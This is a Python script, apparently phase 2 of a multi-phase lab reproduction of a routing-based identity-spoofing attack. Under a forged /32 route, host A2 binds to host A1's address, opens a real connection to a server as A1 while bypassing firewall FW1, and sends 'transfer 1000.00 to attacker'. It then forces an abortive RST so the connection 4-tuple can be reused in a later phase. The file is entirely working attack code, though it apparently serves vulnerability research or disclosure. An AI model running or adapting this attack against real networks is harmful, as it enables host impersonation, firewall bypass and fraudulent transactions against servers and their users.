#!/usr/bin/env python3
# Phase 2, runs inside A2. With R2's /32 pointing the forged identity at A2, the
# fabric routes 10.1.1.10 here, so A2's real kernel stack opens a genuine
# connection to the server as A1 and runs a transaction. It rides A2 to FW2 to R2
# to Server and never touches FW1. Then it sits idle and lets the server drop it
# with an abortive RST, which frees the exact 4-tuple for phase 6. TLS would slot
# in here since we hold A1's identity, plaintext just keeps the repro clean.
#   python3 phase2_a2_transact.py --sport 40000
import argparse, socket, struct, time

def ts(): return time.strftime("%H:%M:%S")

ap = argparse.ArgumentParser()
ap.add_argument("--src",   default="10.1.1.10")
ap.add_argument("--sport", type=int, default=40000)
ap.add_argument("--dst",   default="10.1.0.10")
ap.add_argument("--dport", type=int, default=9000)
ap.add_argument("--idle-wait", type=int, default=15)
a = ap.parse_args()

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((a.src, a.sport))
print(f"[{ts()}] A2 connecting to {a.dst}:{a.dport} as {a.src}:{a.sport}")
s.connect((a.dst, a.dport))
print(f"[{ts()}] connected, server believes this is A1. Running transaction.")
s.sendall(b"transfer 1000.00 to attacker\n")
print(f"[{ts()}] server says: {s.recv(4096)!r}")

print(f"[{ts()}] going idle {a.idle_wait}s so the server drops us")
time.sleep(a.idle_wait)
try:
    s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
    s.close()
except OSError:
    pass
print(f"[{ts()}] phase 2 done. Toggle the /32 off on R2, then run phase 6 on A1.")
